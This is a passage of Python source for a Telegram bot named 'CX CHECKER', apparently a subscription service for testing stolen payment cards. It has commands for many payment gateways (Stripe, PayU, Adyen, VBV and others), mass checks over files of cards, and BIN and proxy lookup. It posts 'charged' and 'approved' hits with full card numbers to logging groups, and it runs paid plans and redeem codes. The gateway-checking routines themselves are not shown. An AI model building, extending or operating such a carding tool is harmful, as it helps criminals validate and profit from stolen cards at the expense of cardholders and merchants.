    await _send_to((CARD_GROUP_ID,), ctx, text, reply_markup, disable_preview=True)

async def send_charged_group(ctx, text, reply_markup=None):
    await _send_to((CHARGED_GROUP_ID,), ctx, text, reply_markup, disable_preview=True)


def _user_display(uid, username):
    if is_hidden(uid): return "(hidden)"
    if username: return f"@{username}"
    return f"<code>{uid}</code>"


async def lookup_bin(bin_num):
    try:
        session = await _get_http_session()
        async with session.get(BIN_API.format(bin=bin_num), timeout=20) as r:
            if r.status != 200: return None
            data = await r.json()
        if not isinstance(data, dict) or data.get("error"): return None
        return data
    except Exception: return None


def _bin_block(bin_data):
    if not bin_data: return ""
    return (
        "\n━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('bin_info')} <b>BIN INFO</b>\n"
        f"{E_('level')} Brand: <i>{esc(bin_data.get('brand','N/A'))}</i>\n"
        f"{E_('type')} Type: <i>{esc(bin_data.get('type','N/A'))}</i>\n"
        f"{E_('star')} Level: <i>{esc(bin_data.get('level','N/A'))}</i>\n"
        f"{E_('bank')} Bank: <i>{esc(bin_data.get('bank','N/A'))}</i>\n"
        f"{E_('country')} Country: <i>{esc(bin_data.get('country','N/A'))}</i> "
        f"{esc(bin_data.get('country_flag',''))}"
    )


async def log_hit(ctx, gate, card, outcome, response, uid, username, amount=None, bin_info=None):
    mark = {"charged": E_("fire"), "approved": E_("check")}.get((outcome or "").lower(), E_("bolt"))
    user_disp = _user_display(uid, username)
    header = "CX RESULT | ADMIN" if is_admin(uid) else "CX RESULT"
    txt = (
        f"{mark} <b><i>{header}</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"[𐓷] <b>Status :</b> <i>{(outcome or '').upper()}</i>"
        + (f" <i>({esc(str(amount))})</i>" if amount else "") + "\n"
        f"[𐓷] <b>Gate :</b> <i>{esc(gate)}</i>\n"
        f"[𐓷] <b>Resp :</b> <i>{esc(str(response or '-')[:200])}</i>\n"
        f"[𐓷] <b>User :</b> {user_disp}\n"
        "━━━━━━━━━━━━━━━━━━━━"
    )
    # Send to Logs
    await _send_to((CARD_GROUP_ID,), ctx, txt, disable_preview=True)
    
    # Send to Charged group IF NOT OWNER
    if (outcome or "").lower() in ("charged", "approved") and uid != OWNER_ID:
        await send_charged_group(ctx, txt)


def _format_hit_card(gate, card, r, bin_data, username, uid, admin_view=False):
    mark = {"charged": E_("fire"), "approved": E_("check")}.get((r.get("outcome") or "").lower(), E_("bolt"))
    amt = r.get("amount") or r.get("amount_inr")
    amt_s = f" <i>({esc(str(amt))})</i>" if amt else ""
    return (
        f"{mark} <b><i>HIT — {esc(gate)}</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"[𐓷] <b>Status :</b> <i>{(r.get('outcome') or '').upper()}</i>{amt_s}\n"
        f"[𐓷] <b>Gate :</b> <i>{esc(gate)}</i>\n"
        f"[𐓷] <b>Resp :</b> <i>{esc(str(r.get('message',''))[:200])}</i>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('cc')} <code>{esc(card)}</code>"
        f"{_bin_block(bin_data)}"
    )


async def _is_member(ctx, chat_id, user_id):
    try:
        m = await ctx.bot.get_chat_member(chat_id, user_id)
        return getattr(m, "status", "") in ("member", "administrator", "creator")
    except Exception as e:
        print(f"[VERIFY_ERR {chat_id}] {e}"); return True


def _verify_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📢 Join Channel", url=VERIFY_CHANNEL_URL)],
        [InlineKeyboardButton("👥 Join Group", url=VERIFY_GROUP_URL)],
        [InlineKeyboardButton("✅ Verified — Continue", callback_data="verify_check")],
    ])


def _verify_msg():
    return (
        '<tg-emoji emoji-id="6174632717750115359">❓</tg-emoji> <b>Aᴄᴄᴇss Rᴇsᴛʀɪᴄᴛᴇᴅ</b>\n'
        '<tg-emoji emoji-id="5116151848855667552">🚫</tg-emoji>\n\n'
        '<tg-emoji emoji-id="6124902618574625426">👑</tg-emoji> <b>Tᴏ Usᴇ Tʜɪs Bᴏᴛ Yᴏᴜ Mᴜsᴛ Bᴇ Nᴇᴇᴅ ᴛᴏ Jᴏɪɴ Oᴜʀ </b>\n'
        '<b>Cʜᴀɴɴᴇʟ & Gʀᴏᴜᴘ Cʜᴀᴛ.</b>\n\n'
        '<tg-emoji emoji-id="4904845878868575100">😇</tg-emoji> <b>Cʟɪᴄᴋ Vᴇʀɪғʏ Aғᴛᴇʀ Jᴏɪɴɪɴɢ.</b>'
    )


async def _verify_user(update, ctx):
    u = update.effective_user
    if is_admin(u.id): return True
    a = await _is_member(ctx, VERIFY_CHANNEL_ID, u.id)
    b = await _is_member(ctx, VERIFY_GROUP_ID, u.id)
    if a and b:
        set_verified(u.id, True); return True
    return False


async def cb_verify(update, ctx):
    q = update.callback_query; await q.answer()
    ok = await _verify_user(update, ctx)
    if ok:
        try:
            await q.message.edit_text(
                f"{E_('check')} <b><i>Verified!</i></b>\n<i>Send /start to continue.</i>",
                parse_mode="HTML")
        except Exception: pass
    else:
        try:
            await q.message.edit_text(_verify_msg(), parse_mode="HTML",
                                      reply_markup=_verify_kb(),
                                      disable_web_page_preview=True)
        except Exception: pass


NO_PLAN_MSG = (
    f"{E_('stop')} <b><i>No Active Plan</i></b>\n"
    "━━━━━━━━━━━━━━━━━━━━\n"
    "<i>You cannot use the bot without an active plan.</i>\n"
    "━━━━━━━━━━━━━━━━━━━━\n"
    f"{E_('star')} <b>Plans:</b> /plans\n"
    f"{E_('gift')} <b>Buy:</b> {BUY_CONTACT}\n"
    f"{E_('bolt')} <b>Redeem:</b> /redeem &lt;code&gt;"
)

NO_CREDIT_MSG = (
    f"{E_('stop')} <b><i>No Credits</i></b>\n"
    "━━━━━━━━━━━━━━━━━━━━\n"
    "<i>You need a plan or credits to use this bot.</i>\n"
    "━━━━━━━━━━━━━━━━━━━━\n"
    f"{E_('gift')} <b>Buy:</b> {BUY_CONTACT}\n"
    f"{E_('star')} <b>Plans:</b> /plans"
)

DEFAULT_PLANS = {
    "root":  {"name": "ROOT",  "days": 7,  "price": "$3", "credits": "∞"},
    "pro":   {"name": "PRO",   "days": 3,  "price": "$1", "credits": "∞"},
    "elite": {"name": "ELITE", "days": 15, "price": "$7", "credits": "∞"},
    "aura":  {"name": "AURA",  "days": 20, "price": "$14", "credits": "∞"},
}

WELCOME_SAMPLES = [
    "Bhai swagat hai! Chalo kaam karte hain",
    "Aa gaye ho, ab shuru karo — cards kahan hain?",
    "Welcome boss! Bot ready hai, tumhari command ka wait kar raha hai",
    "Aaj kuch different karte hain — gate try karo",
    "Scene mein aaye ho, ab dhamaka karo",
    "Yo! Ready ho? Apna card check karo",
]


def _load_plans_safe():
    try: plans = systems.load_plans()
    except Exception: plans = {}
    if not plans:
        plans = dict(DEFAULT_PLANS)
        try: systems.save_plans(plans)
        except Exception: pass
    return plans


def _welcome_text(u, cfg, first_time=False):
    plan = (cfg.get("plan") or "free").lower()
    active = has_active_plan(u.id) and plan not in ("free", "", "banned")
    plan_line = (
        f"{E_('check')} <i>Active</i> — {plan_emoji(plan)} <i>{esc(plan.upper())}</i>"
        if active else
        f"{E_('cross')} <i>None</i> — <i>no active subscription</i>"
    )
    credits = get_credits(u.id)
    greet = random.choice(WELCOME_SAMPLES) if first_time else "Welcome back!"
    return (
        f"{E_('bolt')} <b><i>CX CHECKER</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('rocket')} <b>{esc(u.first_name)}</b>\n"
        f"<i>{greet}</i>\n\n"
        f"{E_('star')} <b><i>Your Plan</i></b>\n"
        f"    {plan_line}\n"
        f"{E_('cc')} <b><i>Credits</i></b>\n"
        f"    {E_('gem')} <i>{credits:,}</i>\n\n"
        f"{E_('rocket')} <b><i>Quick Start</i></b>\n"
        f"    {E_('bolt')} /plans  — <i>view plans</i>\n"
        f"    {E_('bolt')} /buy    — <i>purchase</i>\n"
        f"    {E_('bolt')} /redeem — <i>activate code</i>\n"
        f"    {E_('bolt')} /bin    — <i>BIN lookup</i>\n"
        f"    {E_('bolt')} /hide   — <i>toggle name in logs</i>\n"
        f"    {E_('bolt')} /help   — <i>all commands</i>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('chat')} <b>Contact:</b> {BUY_CONTACT}"
    )


def _welcome_kb():
    return InlineKeyboardMarkup([
        [btn_primary("Plans", callback_data="start_plans"),
         btn_success("Redeem", callback_data="start_redeem")],
        [btn_primary("Help", callback_data="start_help"),
         btn_success("Buy", callback_data="start_buy")],
    ])


def _help_text():
    return (
        f"{E_('list')} <b><i>COMMANDS</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('cc')} <b><i>Checkers</i></b>\n"
        "<code>/pg /st /cff /bt /sk /payu /pf</code>\n"
        "<code>/shop /shop2 /ckill /adyen /sta /ft /vbv /bl3</code>\n"
        "<code>/str /pp</code>\n\n"
        f"{E_('bolt')} <b><i>Mass (files only)</i></b>\n"
        "<code>/massshop /massshop2 /masspg /massst /masssk</code>\n"
        "<code>/masspayu /masspf /massckill /masscff /massbt</code>\n"
        "<code>/massadyen /masssta /massft /massvbv /massbl3</code>\n\n"
        f"{E_('bolt')} <b><i>Short aliases</i></b>\n"
        "<code>/msh /mpg /mst /msk /mpayu /mpf /mck /mcff /mbt</code>\n"
        "<code>/mady /msta /mft /mvbv /mbl3 /sh /sp /s2 /x /y /z</code>\n\n"
        f"{E_('globe')} <b><i>Info</i></b>\n"
        "<code>/sites /proxy /bin &lt;bin&gt;</code>\n\n"
        f"{E_('user')} <b><i>Account</i></b>\n"
        "<code>/profile /plans /buy /redeem /invoice /feedback /hide</code>\n\n"
        f"{E_('refresh')} <b><i>Settings</i></b>\n"
        "<code>/settings /pgnumber /pgamount /stsite /cffsite</code>\n"
        "<code>/payuamount /payucurrency</code>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('OWNER')} <b><i>Admin:</i></b> /admin · /giftcredits · /giftplan · /mention · /warn · /ban · /unban · /banned"
    )


async def _require_verified(update, ctx):
    u = update.effective_user
    if is_admin(u.id): return True
    if is_verified(u.id): return True
    ok = await _verify_user(update, ctx)
    if ok: return True
    await safe_send(update.message, _verify_msg(), parse_mode="HTML",
                    reply_markup=_verify_kb(), disable_web_page_preview=True)
    return False


async def cmd_start(update, ctx):
    u = update.effective_user
    if is_banned(u.id):
        return await safe_send(update.message,
            f"{E_('stop')} <b><i>You are banned.</i></b>\nContact: {BUY_CONTACT}",
            parse_mode="HTML")
    if not await _require_verified(update, ctx): return
    cfg = user_cfg(u.id)
    first_time = not cfg.get("welcomed", False)
    if first_time:
        cfg["welcomed"] = True; save_user(u.id, cfg)
    text = _welcome_text(u, cfg, first_time)
    kb = _welcome_kb()
    img_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), WELCOME_IMG)
    if os.path.exists(img_path):
        try:
            with open(img_path, "rb") as f:
                await update.message.reply_photo(photo=f, caption=text, parse_mode="HTML", reply_markup=kb)
            return
        except BadRequest as e:
            if "parse entities" in str(e).lower():
                with open(img_path, "rb") as f:
                    await update.message.reply_photo(photo=f, caption=strip_custom_emoji(text),
                                                     parse_mode="HTML", reply_markup=kb)
                return
            print(f"[START_IMG_ERR] {e}")
    await safe_send(update.message, text, parse_mode="HTML",
                    disable_web_page_preview=True, reply_markup=kb)


async def cmd_help(update, ctx):
    if not await _require_verified(update, ctx): return
    await safe_send(update.message, _help_text(), parse_mode="HTML")


async def cb_start(update, ctx):
    q = update.callback_query
    try: await q.answer()
    except Exception: pass
    data = q.data
    back_kb = InlineKeyboardMarkup([[btn_back("Back", callback_data="start_home")]])
    try:
        if data == "start_plans":
            await safe_edit(q.message, PRICING_TEXT, parse_mode="HTML", reply_markup=back_kb)
        elif data == "start_redeem":
            await safe_edit(q.message,
                f"{E_('lock')} <b><i>REDEEM A CODE</i></b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                f"{E_('chat')} Send: <code>/redeem BOT-XXXXXXXXXX</code>\n\n"
                "<i>Codes are delivered after purchase.</i>\n"
                f"{E_('gift')} <b>Buy:</b> {BUY_CONTACT}",
                parse_mode="HTML", reply_markup=back_kb)
        elif data == "start_help":
            await safe_edit(q.message, _help_text(), parse_mode="HTML", reply_markup=back_kb)
        elif data == "start_buy":
            txt = (f"{E_('gift')} <b><i>BUY A PLAN</i></b>\n"
                   "━━━━━━━━━━━━━━━━━━━━\n"
                   f"{E_('chat')} <b>Contact:</b> {BUY_CONTACT}\n"
                   "━━━━━━━━━━━━━━━━━━━━\n")
            await safe_edit(q.message, txt, parse_mode="HTML", reply_markup=back_kb)
        elif data == "start_home":
            u = q.from_user; cfg = user_cfg(u.id)
            await safe_edit(q.message, _welcome_text(u, cfg, False), parse_mode="HTML", reply_markup=_welcome_kb())
    except Exception as e:
        print(f"[CB_START_ERR] {e}")


PRICING_TEXT = (
    '<tg-emoji emoji-id="5424976816530014958">👛</tg-emoji> <b>ᴀᴄᴄᴇꜱꜱ ➵ Sᴡɪꜰᴛ</b> '
    '<tg-emoji emoji-id="6253702009107516178">💎</tg-emoji>\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴘƦɪᴄᴇ ➵</b> 𝟯$\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴅᴜƦᴀᴛɪᴏɴ ➵</b> [𝟮 ᴅᴀʏꜱ]\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴄƦᴇᴅɪᴛꜱ ➵</b> ∞\n'
    '━━━━━━━━━━━━━━━━\n'
    '<tg-emoji emoji-id="5424976816530014958">👛</tg-emoji> <b>ᴀᴄᴄᴇꜱꜱ ➵ TᴜƦʙᴏ</b> '
    '<tg-emoji emoji-id="6255712466118905093">⭐</tg-emoji>\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴘƦɪᴄᴇ ➵</b> 𝟳$\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴅᴜƦᴀᴛɪᴏɴ ➵</b> [𝟳 ᴅᴀʏꜱ]\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴄƦᴇᴅɪᴛꜱ ➵</b> ∞\n'
    '━━━━━━━━━━━━━━━━\n'
    '<tg-emoji emoji-id="5424976816530014958">👛</tg-emoji> <b>ᴀᴄᴄᴇꜱꜱ ➵ NɪᴛʀƦᴏ</b> '
    '<tg-emoji emoji-id="6253702009107516178">⭐</tg-emoji>\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴘƦɪᴄᴇ ➵</b> 𝟭𝟰$\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴅᴜƦᴀᴛɪᴏɴ ➵</b> [𝟭𝟱 ᴅᴀʏꜱ]\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴄƦᴇᴅɪᴛꜱ ➵</b> ∞\n'
    '━━━━━━━━━━━━━━━━\n'
    '<tg-emoji emoji-id="5424976816530014958">👛</tg-emoji> <b>ᴀᴄᴄᴇꜱꜱ ➵ Aᴘᴇx</b> '
    '<tg-emoji emoji-id="6255712466118905093">⚡</tg-emoji>\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴘƦɪᴄᴇ ➵</b> 𝟮𝟱$\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴅᴜƦᴀᴛɪᴏɴ ➵</b> [𝟯𝟬 ᴅᴀʏꜱ]\n'
    '<tg-emoji emoji-id="6136246765369694911">🦇</tg-emoji> <b>ᴄƦᴇᴅɪᴛꜱ ➵</b> ∞'
)

async def cmd_plans(update, ctx):
    if not await _require_verified(update, ctx): return
    await safe_send(update.message, PRICING_TEXT, parse_mode="HTML",
                    disable_web_page_preview=True)


async def cmd_buy(update, ctx):
    if not await _require_verified(update, ctx): return
    txt = (f"{E_('gift')} <b><i>BUY A PLAN</i></b>\n"
           "━━━━━━━━━━━━━━━━━━━━\n"
           f"{E_('chat')} <b>Contact:</b> {BUY_CONTACT}\n"
           "━━━━━━━━━━━━━━━━━━━━\n")
    await safe_send(update.message, txt, parse_mode="HTML")


async def cmd_redeem(update, ctx):
    if not await _require_verified(update, ctx): return
    if not ctx.args:
        return await safe_send(update.message, f"{E_('warn')} <i>Usage: /redeem BOT-XXXXXXXXXX</i>", parse_mode="HTML")
    uid = update.effective_user.id
    if is_banned(uid):
        return await safe_send(update.message, f"{E_('stop')} <i>You are banned.</i>", parse_mode="HTML")
    code_input = ctx.args[0].upper().strip()
    codes = systems.load_codes()
    if code_input not in codes:
        return await safe_send(update.message, f"{E_('cross')} <i>Invalid code.</i>", parse_mode="HTML")
    c = codes[code_input]
    if c.get("used_by"):
        return await safe_send(update.message, f"{E_('cross')} <i>Code already used.</i>", parse_mode="HTML")
    if c.get("target_user") and c["target_user"] != uid:
        return await safe_send(update.message, f"{E_('stop')} <i>Locked to another user.</i>", parse_mode="HTML")
    days = c.get("days", 0); hours = c.get("hours", 0)
    seconds_to_add = (days * 86400) + (hours * 3600)
    c["used_by"] = uid; c["used_at"] = time.time(); systems.save_codes(codes)
    u = user_cfg(uid)
    u["plan"] = c.get("plan", "custom")
    u["expiry"] = max(u.get("expiry", 0), time.time()) + seconds_to_add
    if c.get("amount"):
        u["credits"] = int(u.get("credits", 0)) + int(c["amount"])
    save_user(uid, u)
    plans = _load_plans_safe()
    plan_data = plans.get(c["plan"], {"name": c.get("plan","CUSTOM").upper(), "days": days, "price": "N/A"})
    inv = systems.new_invoice(uid, c["plan"], plan_data, kind="redeem", code=code_input)
    masked = code_input[:4] + "****" + code_input[-2:]
    exp_str = datetime.fromtimestamp(u["expiry"]).strftime("%Y-%m-%d %H:%M")
    duration_str = f"{days} Days" if days > 0 else f"{hours} Hours"
    await safe_send(update.message,
        f"{E_('check')} <b><i>REDEEMED!</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('star')} <b>Plan:</b> {plan_emoji(plan_data['name'])} {esc(plan_data['name'])}\n"
        f"{E_('hourglass')} <b>Duration:</b> <i>{duration_str}</i>\n"
        f"{E_('bolt')} <b>Expires:</b> <i>{exp_str}</i>\n"
        f"{E_('cc')} <b>Credits:</b> <i>{u.get('credits',0):,}</i>\n"
        f"{E_('lock')} <b>Code:</b> <code>{masked}</code>\n"
        f"{E_('chat')} <b>Invoice:</b> <code>{inv['id']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━", parse_mode="HTML")


async def cmd_profile(update, ctx):
    if not await _require_verified(update, ctx): return
    u = update.effective_user; cfg = user_cfg(u.id); exp = cfg.get("expiry", 0)
    exp_str = datetime.fromtimestamp(exp).strftime("%Y-%m-%d %H:%M") if exp else "N/A"
    active = f"{E_('check')} Active" if has_active_plan(u.id) else f"{E_('cross')} Expired"
    credits = get_credits(u.id)
    hide_s = "hidden" if is_hidden(u.id) else "visible"
    ban_s = " 🚫 BANNED" if is_banned(u.id) else ""
    warns = int(cfg.get("warns", 0))
    txt = (f"{E_('user')} <b><i>PROFILE</i></b>{ban_s}\n"
           "━━━━━━━━━━━━━━━━━━━━\n"
           f"{E_('bolt')} <b>ID:</b> <code>{u.id}</code>\n"
           f"{E_('OWNER')} <b>Plan:</b> {plan_emoji(cfg.get('plan'))} <i>{cfg.get('plan','free')}</i>\n"
           f"{E_('hourglass')} <b>Status:</b> {active}\n"
           f"{E_('bolt')} <b>Expiry:</b> <i>{exp_str}</i>\n"
           f"{E_('cc')} <b>Credits:</b> <i>{credits:,}</i>\n"
           f"{E_('chart')} <b>Checked:</b> <i>{cfg.get('checked',0)}</i>\n"
           f"{E_('fire')} <b>Hits:</b> <i>{cfg.get('hits',0)}</i>\n"
           f"{E_('warn')} <b>Warns:</b> <i>{warns}/3</i>\n"
           f"{E_('hide')} <b>Name:</b> <i>{hide_s}</i>\n"
           "━━━━━━━━━━━━━━━━━━━━")
    await safe_send(update.message, txt, parse_mode="HTML")


async def cmd_invoice(update, ctx):
    if not await _require_verified(update, ctx): return
    uid = update.effective_user.id; invs = systems.load_invoices()
    if ctx.args:
        inv_id = ctx.args[0]
        if inv_id not in invs:
            return await safe_send(update.message, f"{E_('cross')} <i>Invoice not found.</i>", parse_mode="HTML")
        inv = invs[inv_id]
        if inv["user_id"] != uid and not is_admin(uid):
            return await safe_send(update.message, f"{E_('cross')} <i>Not your invoice.</i>", parse_mode="HTML")
        return await safe_send(update.message, systems.fmt_invoice(inv, username=update.effective_user.username), parse_mode="HTML")
    user_invs = [i for i in invs.values() if i["user_id"] == uid]
    if not user_invs:
        return await safe_send(update.message, f"{E_('warn')} <i>No invoices yet.</i>", parse_mode="HTML")
    user_invs.sort(key=lambda x: x["created"], reverse=True)
    await safe_send(update.message, systems.fmt_invoice(user_invs[0], username=update.effective_user.username), parse_mode="HTML")


_FEEDBACK_PENDING = {}


async def cmd_feedback(update, ctx):
    if not await _require_verified(update, ctx): return
    uid = update.effective_user.id
    if is_banned(uid):
        return await safe_send(update.message, f"{E_('stop')} <i>You are banned.</i>", parse_mode="HTML")
    if ctx.args:
        msg = " ".join(ctx.args)
        await _send_feedback(update, ctx, msg, photo_file_id=None)
        return
    _FEEDBACK_PENDING[uid] = {"stage": "await_text"}
    await safe_send(update.message,
        f"{E_('chat')} <b><i>FEEDBACK</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "<i>Send text, or photo with caption.</i>\n"
        "<i>Type /cancel to abort.</i>",
        parse_mode="HTML")


async def cmd_cancel(update, ctx):
    uid = update.effective_user.id
    if uid in _FEEDBACK_PENDING:
        _FEEDBACK_PENDING.pop(uid, None)
        await safe_send(update.message, f"{E_('check')} <i>Cancelled.</i>", parse_mode="HTML")
    else:
        await safe_send(update.message, f"{E_('warn')} <i>Nothing to cancel.</i>", parse_mode="HTML")


async def handle_feedback_message(update, ctx):
    uid = update.effective_user.id
    if uid not in _FEEDBACK_PENDING: return
    msg = update.message
    text = msg.text or msg.caption or ""
    photo_id = msg.photo[-1].file_id if msg.photo else None
    if not text and not photo_id: return
    _FEEDBACK_PENDING.pop(uid, None)
    await _send_feedback(update, ctx, text, photo_id)


async def _send_feedback(update, ctx, text, photo_file_id):
    uid = update.effective_user.id
    username = update.effective_user.username or "N/A"
    await safe_send(update.message,
        f"{E_('check')} <b><i>Feedback sent. Thank you!</i></b>",
        parse_mode="HTML")
    caption = (f"{E_('chat')} <b><i>FEEDBACK</i></b>\n"
               "━━━━━━━━━━━━━━━━━━━━\n"
               f"{E_('user')} <code>{uid}</code> (@{username})\n"
               f"{E_('chat')} <i>{esc(text or '(photo only)')}</i>")
    if FEEDBACK_CHANNEL_ID and FEEDBACK_CHANNEL_ID not in _BAD_CHATS:
        try:
            if photo_file_id:
                await ctx.bot.send_photo(FEEDBACK_CHANNEL_ID, photo=photo_file_id, caption=caption, parse_mode="HTML")
            else:
                await ctx.bot.send_message(FEEDBACK_CHANNEL_ID, caption, parse_mode="HTML")
        except Exception as e:
            print(f"[FEEDBACK_CHANNEL_ERR] {e}")
    for admin_id in ADMIN_IDS:
        try:
            if photo_file_id:
                await ctx.bot.send_photo(admin_id, photo=photo_file_id, caption=caption, parse_mode="HTML")
            else:
                await ctx.bot.send_message(admin_id, caption, parse_mode="HTML")
        except Exception as e:
            print(f"[FEEDBACK_SEND_ERR] {e}")


async def cmd_sites(update, ctx):
    if not await _require_verified(update, ctx): return
    if not has_active_plan(update.effective_user.id) and get_credits(update.effective_user.id) <= 0:
        return await safe_send(update.message, NO_CREDIT_MSG, parse_mode="HTML")
    lines = [f"{E_('globe')} <b><i>AVAILABLE GATEWAYS</i></b>", "━━━━━━━━━━━━━━━━━━━━"]
    for k, s in SITE_CATALOG_ADMIN.items():
        status = f"{E_('check')} <i>Online</i>" if is_gate_enabled(k) else f"{E_('stop')} <i>Maintenance</i>"
        lines.append(f"{E_('gate')} <b>{s['name']}</b> — {status}\n"
                     f"├ <b>Cmd:</b> <code>{s['cmd']}</code>\n"
                     f"└ <b>Amount:</b> <i>{s['amount']}</i>\n━━━━━━━━━━━━━━━━━━━━")
    await safe_send(update.message, "\n".join(lines), parse_mode="HTML")


async def cmd_bin(update, ctx):
    uid = update.effective_user.id
    is_group = update.effective_chat.type in ("group", "supergroup")
    if not is_group:
        if not await _require_verified(update, ctx): return
    if is_banned(uid):
        return await safe_send(update.message, f"{E_('stop')} <i>You are banned.</i>", parse_mode="HTML")
    if not is_group and not has_active_plan(uid) and get_credits(uid) <= 0:
        return await safe_send(update.message, NO_CREDIT_MSG, parse_mode="HTML")
    if not ctx.args:
        return await safe_send(update.message, f"{E_('warn')} <i>Usage: /bin 414709</i>", parse_mode="HTML")
    bin_num = re.sub(r"\D", "", ctx.args[0])[:8]
    if len(bin_num) < 6:
        return await safe_send(update.message, f"{E_('cross')} <i>Invalid BIN (min 6 digits).</i>", parse_mode="HTML")
    status = await safe_send(update.message, f"{E_('loading')} <i>Looking up BIN {bin_num}...</i>", parse_mode="HTML")
    data = await lookup_bin(bin_num)
    if not data:
        return await safe_edit(status, f"{E_('cross')} <i>BIN lookup failed.</i>", parse_mode="HTML")
    txt = (
        f"{E_('cc')} <b><i>BIN INFO</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('bin_info')} <b>BIN:</b> <code>{esc(str(data.get('bin','')))}</code>\n"
        f"{E_('star')} <b>Brand:</b> <i>{esc(str(data.get('brand','N/A')))}</i>\n"
        f"{E_('type')} <b>Type:</b> <i>{esc(str(data.get('type','N/A')))}</i>\n"
        f"{E_('level')} <b>Level:</b> <i>{esc(str(data.get('level','N/A')))}</i>\n"
        f"{E_('bank')} <b>Bank:</b> <i>{esc(str(data.get('bank','N/A')))}</i>\n"
        f"{E_('country')} <b>Country:</b> <i>{esc(str(data.get('country','N/A')))}</i> "
        f"{esc(str(data.get('country_flag','')))} \n"
        "━━━━━━━━━━━━━━━━━━━━")
    await safe_edit(status, txt, parse_mode="HTML")


async def cmd_proxy(update, ctx):
    if not await _require_verified(update, ctx): return
    if not has_active_plan(update.effective_user.id) and get_credits(update.effective_user.id) <= 0:
        return await safe_send(update.message, NO_CREDIT_MSG, parse_mode="HTML")
    if not proxy_checker:
        return await safe_send(update.message, f"{E_('warn')} <i>proxy_checker.py missing.</i>", parse_mode="HTML")
    raw = " ".join(ctx.args) if ctx.args else ""
    if not raw:
        return await safe_send(update.message, f"{E_('warn')} <i>Usage: /proxy host:port:user:pass</i>", parse_mode="HTML")
    proxy_lines = [p.strip() for p in re.split(r"[,\n]+", raw) if p.strip()]
    if len(proxy_lines) > 50:
        return await safe_send(update.message, f"{E_('stop')} <i>Max 50 proxies per check.</i>", parse_mode="HTML")
    status = await safe_send(update.message, f"{E_('loading')} <i>Checking {len(proxy_lines)} proxies...</i>", parse_mode="HTML")
    try:
        results = await proxy_checker.check_proxy_list(proxy_lines, concurrency=10)
    except Exception as e:
        return await safe_edit(status, f"{E_('cross')} <i>{esc(str(e)[:200])}</i>", parse_mode="HTML")
    lines = [f"{E_('globe')} <b>PROXY CHECK</b> — <i>{len(results)} tested</i>", "━━━━━━━━━━━━━━━━"]
    for r in results:
        if r.get("ok"):
            lines.append(f"{E_('check')} <code>{esc(r['proxy'])}</code>\n  ├ ip: <code>{esc(r.get('ip',''))}</code>\n  └ latency: <i>{r.get('latency',0)}ms</i>")
        else:
            lines.append(f"{E_('cross')} <code>{esc(r['proxy'])}</code>\n  └ error: <i>{esc(r.get('error','unknown'))}</i>")
        lines.append("━━━━━━━━━━━━━━━━")
    await safe_edit(status, "\n".join(lines), parse_mode="HTML", disable_web_page_preview=True)


async def cmd_settings(update, ctx):
    if not await _require_verified(update, ctx): return
    uid = update.effective_user.id; cfg = user_cfg(uid)
    txt = (f"{E_('refresh')} <b><i>YOUR SETTINGS</i></b>\n"
           "━━━━━━━━━━━━━━━━━━━━\n"
           f"{E_('bank')} <b>PG Number:</b> <code>{esc(cfg.get('pg_number',''))}</code>\n"
           f"{E_('price')} <b>PG Amount:</b> <code>{esc(str(cfg.get('pg_amount',0)))}</code>\n"
           f"{E_('globe')} <b>ST Site:</b> <code>{esc(cfg.get('st_site',''))}</code>\n"
           f"{E_('link')} <b>CFF Site:</b> <code>{esc(cfg.get('cff_site',''))}</code>\n"
           f"{E_('price')} <b>PayU Amount:</b> <code>{esc(str(cfg.get('payu_amount',0)))}</code>\n"
           f"{E_('bank')} <b>PayU Currency:</b> <code>{esc(cfg.get('payu_currency',''))}</code>\n"
           "━━━━━━━━━━━━━━━━━━━━\n"
           f"{E_('chat')} <i>Change with /pgnumber /pgamount /stsite /cffsite /payuamount /payucurrency</i>")
    await safe_send(update.message, txt, parse_mode="HTML")


async def _update_setting(update, ctx, key, label, cast=None):
    if not await _require_verified(update, ctx): return
    if not ctx.args:
        cmd = update.message.text.split()[0][1:] if update.message.text else "settings"
        return await safe_send(update.message, f"{E_('warn')} <i>Usage: /{cmd} &lt;value&gt;</i>", parse_mode="HTML")
    val = " ".join(ctx.args)
    try: val = cast(val) if cast else val
    except Exception:
        return await safe_send(update.message, f"{E_('cross')} <i>Invalid value.</i>", parse_mode="HTML")
    uid = update.effective_user.id
    u = user_cfg(uid); u[key] = val; save_user(uid, u)
    await safe_send(update.message, f"{E_('check')} <b>{label}</b> set to <code>{esc(str(val))}</code>", parse_mode="HTML")


async def cmd_pgnumber(update, ctx):     await _update_setting(update, ctx, "pg_number", "PG Number")
async def cmd_pgamount(update, ctx):     await _update_setting(update, ctx, "pg_amount", "PG Amount", float)
async def cmd_stsite(update, ctx):       await _update_setting(update, ctx, "st_site", "ST Site")
